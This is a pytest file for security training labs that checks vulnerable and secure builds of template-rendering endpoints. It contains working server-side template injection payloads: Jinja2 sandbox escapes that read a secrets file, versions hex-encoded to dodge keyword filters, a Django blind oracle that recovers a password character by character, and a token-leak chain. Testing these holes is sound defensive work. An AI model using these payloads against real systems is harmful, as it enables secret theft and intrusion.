"""Very Hard and Insane GraphQL API labs on the Python image: GQL-VH-02 notification deliverability (Django),
GQL-VH-04 help centre theme snippets (Jinja2) and GQL-INS-02 the helpdesk integration (Django signatures, Jinja2
reply templates). Legitimate use behaves the same in both builds; every injection step of the exploit or chain
works on the vulnerable implementation and fails on the secure one."""
from __future__ import annotations

import hashlib
import hmac
import string

from conftest import TOKEN, run

HELPDESK_TOKEN = "hdi_" + hmac.new(TOKEN.encode(), b"helpdesk-integration-token", hashlib.sha256).hexdigest()[:24]
FORBIDDEN = ("__", "import", "subclasses", "globals", "builtins")


# ---------------------------------------------------------------- GQL-VH-02 notification deliverability (Django)
RELAY_PASSWORD = "m4tq8zke"
ALPHABET = sorted(string.ascii_lowercase + string.digits)
SAMPLE = {"request": {"number": "PR-2026-0418", "amount": "1840.50", "currency": "GBP", "department": "Operations",
                      "cost_center": "OPS-210", "vendor": "Harrow Office Supplies", "description": "Desk chairs",
                      "requester": "Priya Natarajan"},
          "approver": {"full_name": "Marcus Lindqvist", "email": "marcus.lindqvist@kestrelridge.example"},
          "workflow": {"name": "Purchase approval", "step": "Finance review"}}
LEGIT_BODY = "Hello {{ approver.full_name }}, {{ request.number }} needs your approval."


def deliverable(worker, body, subject="{{ request.number }} awaits approval"):
    return run(worker, "deliverability.check", {"subject": subject, "body": body, "sample": SAMPLE})


def oracle(worker, body) -> bool:
    status, response = deliverable(worker, body)
    assert status == 200, response
    return response["result"]["deliverable"]


def _largest_at_most(prefix: str, at_least) -> str:
    """The largest character c with secret[:len(prefix) + 1] >= prefix + c (the oracle answers that question)."""
    low, high = 0, len(ALPHABET) - 1
    while low < high:
        mid = (low + high + 1) // 2
        if at_least(prefix + ALPHABET[mid]):
            low = mid
        else:
            high = mid - 1
    return ALPHABET[low]


def test_vh02_legitimate_and_failing_messages_are_the_same_in_both_builds(make_worker):
    for mode in ("vulnerable", "secure"):
        worker = make_worker("api_vh_deliverability", mode, {"relay_password": RELAY_PASSWORD})
        status, body = deliverable(worker, LEGIT_BODY)
        assert status == 200 and body["result"] == {"deliverable": True}, (mode, body)
        assert oracle(worker, "{% if false %}x{% endif %}") is False
        assert oracle(worker, "{% if %}") is False                       # render errors are not reported
        assert oracle(worker, "{{ approver.full_name }}") is True
        assert oracle(worker, "{% if relay.host == 'relay.kestrelridge.example' %}x{% endif %}") is True
        status, body = deliverable(worker, "   ")
        assert status == 422 and body["error"] == "Enter the notification message."


def test_vh02_vulnerable_relay_password_answers_one_character_at_a_time(make_worker):
    worker = make_worker("api_vh_deliverability", "vulnerable", {"relay_password": RELAY_PASSWORD})
    probe = '{% if relay.password|slice:"0:1" == "<c>" %}x{% endif %}'
    assert oracle(worker, probe.replace("<c>", "m")) is True
    for wrong in ("a", "4", "z", "M"):
        assert oracle(worker, probe.replace("<c>", wrong)) is False
    assert oracle(worker, '{% if relay.password|slice:"3:4" == "q" %}x{% endif %}') is True

    recovered = ""
    for position in range(8):
        recovered += _largest_at_most(recovered, lambda guess, n=position + 1: oracle(
            worker, '{% if relay.password|slice:":' + str(n) + '" >= "' + guess + '" %}x{% endif %}'))
    assert recovered == RELAY_PASSWORD
    assert oracle(worker, '{% if relay.password == "' + recovered + '" %}x{% endif %}') is True


def test_vh02_secure_relay_has_no_password(make_worker):
    worker = make_worker("api_vh_deliverability", "secure", {"relay_password": RELAY_PASSWORD})
    for probe in ('{% if relay.password|slice:"0:1" == "m" %}x{% endif %}',
                  '{% if relay.password %}x{% endif %}',
                  '{% if relay.password == "' + RELAY_PASSWORD + '" %}x{% endif %}',
                  '{% if relay.username %}x{% endif %}'):
        assert oracle(worker, probe) is False


def test_vh02_default_relay_password_is_eight_lowercase_letters_or_digits():
    from nexaflow_worker.labs import api_vh_deliverability

    password = api_vh_deliverability.default_values()["relay_password"]
    assert len(password) == 8 and set(password) <= set(ALPHABET)


# ---------------------------------------------------------------- GQL-VH-04 help centre theme snippets (Jinja2)
PAGE = {"title": "Billing & invoices", "intro": "Answers to common questions about your account.",
        "articles": [{"title": "Download an invoice", "summary": "Find past invoices under Billing."},
                     {"title": "Change your billing contact", "summary": "Owners can update the contact."}]}
THEME_ORG = {"name": "Kestrel Ridge Distribution", "support_email": "support@kestrelridge.example"}
HEADER = '<a class="hc-brand" href="/">{{ org.name }} Help Centre</a>{{ snippet("banner") }}'
BANNER = '<p class="hc-banner">{{ theme.name }}</p>'
FOOTER = 'Contact <a href="mailto:{{ org.support_email }}">{{ org.support_email }}</a>'
SNIPPETS = [{"name": "header", "body": HEADER}, {"name": "banner", "body": BANNER}, {"name": "footer", "body": FOOTER}]
READ_TOKEN = (r"{{ (lipsum|attr('\x5f\x5f\x67lobals\x5f\x5f'))['\x5f\x5fbuil\x74ins\x5f\x5f']['open']"
              r"('/srv/worker/secrets/node-token').read() }}")
CLASS_NAME = r"{{ ''|attr('\x5f\x5fclass\x5f\x5f')|attr('\x5f\x5fname\x5f\x5f') }}"


def preview(worker, layout="", snippets=SNIPPETS, name="Winter 2026"):
    return run(worker, "theme.preview", {"name": name, "layout": layout, "snippets": snippets, "page": PAGE,
                                         "org": THEME_ORG})


def test_vh04_payloads_avoid_the_usual_filter_words():
    for payload in (READ_TOKEN, CLASS_NAME):
        assert not any(word in payload for word in FORBIDDEN), payload


def test_vh04_legitimate_theme_is_identical_in_both_builds(make_worker):
    results = []
    for mode in ("vulnerable", "secure"):
        worker = make_worker("api_vh_themes", mode)
        status, body = preview(worker)
        assert status == 200, (mode, body)
        custom = preview(worker, layout='<div class="hc">{{ snippet("header") }}<h2>{{ page.title }}</h2>'
                                        '{{ snippet("missing") }}</div>')
        assert custom[0] == 200, (mode, custom)
        results.append((body["result"], custom[1]["result"]))
    assert results[0] == results[1]
    html = results[0][0]["html"]
    assert html.startswith('<header class="hc-header"><a class="hc-brand" href="/">Kestrel Ridge Distribution '
                           'Help Centre</a><p class="hc-banner">Winter 2026</p></header>')
    assert "<h1>Billing &amp; invoices</h1>" in html
    assert "<li><strong>Download an invoice</strong> Find past invoices under Billing.</li>" in html
    assert html.endswith('<footer class="hc-footer">Contact <a href="mailto:support@kestrelridge.example">'
                         'support@kestrelridge.example</a></footer>')
    assert results[0][1]["html"] == ('<div class="hc"><a class="hc-brand" href="/">Kestrel Ridge Distribution Help '
                                     'Centre</a><p class="hc-banner">Winter 2026</p><h2>Billing &amp; invoices</h2>'
                                     '</div>')


def test_vh04_invalid_themes_are_refused_in_both_builds(make_worker):
    for mode in ("vulnerable", "secure"):
        worker = make_worker("api_vh_themes", mode)
        status, body = preview(worker, snippets=[{"name": "Header!", "body": "x"}])
        assert status == 422 and body["error"] == ("Snippet names use lowercase letters, digits, hyphens and "
                                                   "underscores (up to 40 characters).")
        status, body = preview(worker, snippets=[{"name": f"s{i}", "body": "x"} for i in range(11)])
        assert status == 422 and body["error"] == "A theme can have at most 10 snippets."
        status, body = preview(worker, layout="x" * 4097)
        assert status == 422 and body["error"] == "The layout is longer than 4,096 characters."


def test_vh04_vulnerable_layout_is_sandboxed(make_worker):
    worker = make_worker("api_vh_themes", "vulnerable")
    status, body = preview(worker, layout=READ_TOKEN)
    assert status == 422 and "unsafe" in body["error"] and TOKEN not in body["error"], body
    assert body["error"] == "Template error: access to attribute '__globals__' of 'function' object is unsafe."
    status, body = preview(worker, layout=CLASS_NAME)
    assert not (status == 200 and "str" in body["result"]["html"]), body


def test_vh04_vulnerable_snippet_reads_the_node_token(make_worker):
    worker = make_worker("api_vh_themes", "vulnerable")
    status, body = preview(worker, snippets=SNIPPETS[:2] + [{"name": "footer", "body": READ_TOKEN}])
    assert status == 200, body
    assert body["result"]["html"].endswith(f'<footer class="hc-footer">{TOKEN}</footer>')
    # A snippet included by another snippet runs the same way.
    status, body = preview(worker, snippets=[{"name": "header", "body": HEADER},
                                             {"name": "banner", "body": CLASS_NAME}])
    assert status == 200 and '<header class="hc-header"><a class="hc-brand" href="/">Kestrel Ridge Distribution ' \
                             'Help Centre</a>str</header>' in body["result"]["html"], body


def test_vh04_snippets_nest_at_most_three_levels(make_worker):
    loop = [{"name": "header", "body": 'x{{ snippet("header") }}'}]
    status, body = preview(make_worker("api_vh_themes", "vulnerable"), snippets=loop)
    assert status == 422 and body["error"] == "Template error: Snippets can be nested at most 3 levels deep."
    status, body = preview(make_worker("api_vh_themes", "secure"), snippets=loop)
    assert status == 422 and body["error"] == "The template could not be rendered."


def test_vh04_secure_snippets_are_sandboxed_too(make_worker):
    worker = make_worker("api_vh_themes", "secure")
    for layout, snippets in (("", SNIPPETS[:2] + [{"name": "footer", "body": READ_TOKEN}]), (READ_TOKEN, SNIPPETS)):
        status, body = preview(worker, layout=layout, snippets=snippets)
        assert status == 422 and body["error"] == "The template could not be rendered.", body
    status, body = preview(worker, snippets=[{"name": "header", "body": CLASS_NAME}])
    assert status != 200 or ">str<" not in body["result"]["html"], body


# ---------------------------------------------------------------- GQL-INS-02 helpdesk integration
AGENT = {"full_name": "Aisha Khan", "first_name": "Aisha", "title": "Customer Success Manager",
         "email": "aisha.khan@kestrelridge.example", "team": "Customer Success"}
SIGNATURE = "{{ agent.full_name }} · {{ agent.title }} · {{ helpdesk.name }}"
TICKET = {"number": "HD-20419", "subject": "Late delivery for PO-7781", "status": "open", "priority": "high",
          "customer_name": "Alder & Finch Engineering", "contact_first_name": "Hannah"}
REPLY_BODY = ("Hi {{ ticket.contact_first_name }}, thanks for contacting us about {{ ticket.subject }}. "
              "{{ agent.first_name }}")
REPLY_TEXT = "Hi Hannah, thanks for contacting us about Late delivery for PO-7781. Aisha"
READ_FILE = "{{ lipsum.__globals__['__builtins__']['open']('/srv/worker/secrets/node-token').read() }}"


def signature(worker, template):
    return run(worker, "helpdesk.signature_preview", {"template": template, "agent": AGENT})


def upsert(worker, key, body, token=HELPDESK_TOKEN, name="Delivery update"):
    return run(worker, "reply_template.upsert", {"token": token, "key": key, "name": name, "body": body,
                                                 "updated_by": "brightdesk-sync"})


def reply_preview(worker, template_id, token=HELPDESK_TOKEN):
    return run(worker, "reply_template.preview", {"token": token, "id": template_id, "ticket": TICKET,
                                                  "agent": {"full_name": "Aisha Khan", "first_name": "Aisha"}})


def test_ins02_legitimate_signature_is_identical_in_both_builds(make_worker):
    results = []
    for mode in ("vulnerable", "secure"):
        status, body = signature(make_worker("api_ins_helpdesk", mode), SIGNATURE)
        assert status == 200, (mode, body)
        results.append(body["result"])
    assert results[0] == results[1] == {"html": "Aisha Khan · Customer Success Manager · Brightdesk"}


def test_ins02_vulnerable_signature_prints_the_integration_token(make_worker):
    worker = make_worker("api_ins_helpdesk", "vulnerable")
    status, body = signature(worker, "{{ helpdesk.integration.client_token }}")
    assert status == 200 and body["result"]["html"] == HELPDESK_TOKEN
    status, body = signature(worker, "{{ helpdesk.integration }} {{ helpdesk.integration.scopes }}")
    assert status == 200 and body["result"]["html"] == "nexaflow-helpdesk (connected) reply_templates"
    status, body = signature(worker, "{% if %}")
    assert status == 422 and body["error"].startswith("Template error:")


def test_ins02_secure_signature_has_no_integration(make_worker):
    worker = make_worker("api_ins_helpdesk", "secure")
    status, body = signature(worker, "{{ helpdesk.integration.client_token }}")
    assert status == 200 and body["result"]["html"] == ""
    status, body = signature(worker, "{{ helpdesk.portal }} {{ helpdesk.status }}")
    assert status == 200 and body["result"]["html"] == "https://help.kestrelridge.example connected"
    status, body = signature(worker, "{{ helpdesk.integration.client_id }} ({{ helpdesk.integration.status }})")
    assert status == 200 and body["result"]["html"] == "nexaflow-helpdesk (connected)"
    status, body = signature(worker, "{% if %}")
    assert status == 422 and body["error"] == "The template could not be rendered."


def test_ins02_token_check_in_both_builds(make_worker):
    for mode in ("vulnerable", "secure"):
        worker = make_worker("api_ins_helpdesk", mode)
        status, body = run(worker, "helpdesk.token_check", {"token": HELPDESK_TOKEN})
        assert status == 200 and body["result"] == {"active": True, "client_id": "nexaflow-helpdesk",
                                                    "scopes": ["reply_templates"]}
        for wrong in ("", "hdi_" + "0" * 24, HELPDESK_TOKEN[:-1], None, 42):
            status, body = run(worker, "helpdesk.token_check", {"token": wrong})
            assert status == 200 and body["result"] == {"active": False}


def test_ins02_reply_templates_in_both_builds(make_worker):
    results = []
    for mode in ("vulnerable", "secure"):
        worker = make_worker("api_ins_helpdesk", mode)
        status, body = upsert(worker, "delivery-update", "Hi {{ ticket.contact_first_name }}")
        assert status == 200, (mode, body)
        created = body["result"]
        assert set(created) == {"id", "key", "name", "source", "updated_at"}
        assert created["id"].startswith("rt_") and created["key"] == "delivery-update"
        assert created["source"] == "integration" and created["name"] == "Delivery update"
        status, body = upsert(worker, "delivery-update", REPLY_BODY, name="Delivery update (v2)")
        assert status == 200 and body["result"]["id"] == created["id"]          # same key: replaced
        status, body = upsert(worker, "refund-status", "Your refund for {{ ticket.number }} is on its way.")
        assert status == 200 and body["result"]["id"] != created["id"]
        status, body = run(worker, "reply_template.list", {"token": HELPDESK_TOKEN})
        assert status == 200
        templates = body["result"]["templates"]
        assert [(t["key"], t["name"], t["source"], t["updated_by"]) for t in templates] == [
            ("delivery-update", "Delivery update (v2)", "integration", "brightdesk-sync"),
            ("refund-status", "Delivery update", "integration", "brightdesk-sync")]
        assert set(templates[0]) == {"id", "key", "name", "source", "updated_by", "updated_at"}
        status, body = reply_preview(worker, created["id"])
        assert status == 200, (mode, body)
        results.append({k: v for k, v in body["result"].items() if k != "id"})
        assert body["result"]["id"] == created["id"]
        status, body = reply_preview(worker, "rt_00000000")
        assert status == 422 and body["error"] == "Unknown reply template."
        status, body = upsert(worker, "Delivery Update!", REPLY_BODY)
        assert status == 422 and body["error"] == ("The template key may use lowercase letters, digits and hyphens "
                                                   "(up to 60 characters).")
    assert results[0] == results[1] == {"key": "delivery-update", "name": "Delivery update (v2)", "text": REPLY_TEXT}


def test_ins02_integration_api_needs_the_token(make_worker):
    for mode in ("vulnerable", "secure"):
        worker = make_worker("api_ins_helpdesk", mode)
        template_id = upsert(worker, "delivery-update", REPLY_BODY)[1]["result"]["id"]
        for wrong in ("", "hdi_" + "0" * 24, None):
            status, body = upsert(worker, "delivery-update", READ_FILE, token=wrong)
            assert status == 422 and body["error"] == "The integration token is not valid."
            status, body = run(worker, "reply_template.list", {"token": wrong})
            assert status == 422 and body["error"] == "The integration token is not valid."
            status, body = reply_preview(worker, template_id, token=wrong)
            assert status == 422 and body["error"] == "The integration token is not valid."
        status, body = reply_preview(worker, template_id)
        assert status == 200 and body["result"]["text"] == REPLY_TEXT          # nothing was replaced


def test_ins02_vulnerable_reply_template_reads_the_node_token(make_worker):
    worker = make_worker("api_ins_helpdesk", "vulnerable")
    status, body = signature(worker, "{{ helpdesk.integration.client_token }}")
    token = body["result"]["html"]
    status, body = upsert(worker, "delivery-update", READ_FILE, token=token)
    assert status == 200, body
    status, body = reply_preview(worker, body["result"]["id"], token=token)
    assert status == 200 and body["result"]["text"] == TOKEN


def test_ins02_secure_reply_template_is_sandboxed(make_worker):
    worker = make_worker("api_ins_helpdesk", "secure")
    status, body = upsert(worker, "delivery-update", READ_FILE)
    assert status == 200, body
    status, body = reply_preview(worker, body["result"]["id"])
    assert status == 422 and body["error"] == "The template could not be rendered."
    assert TOKEN not in str(body)
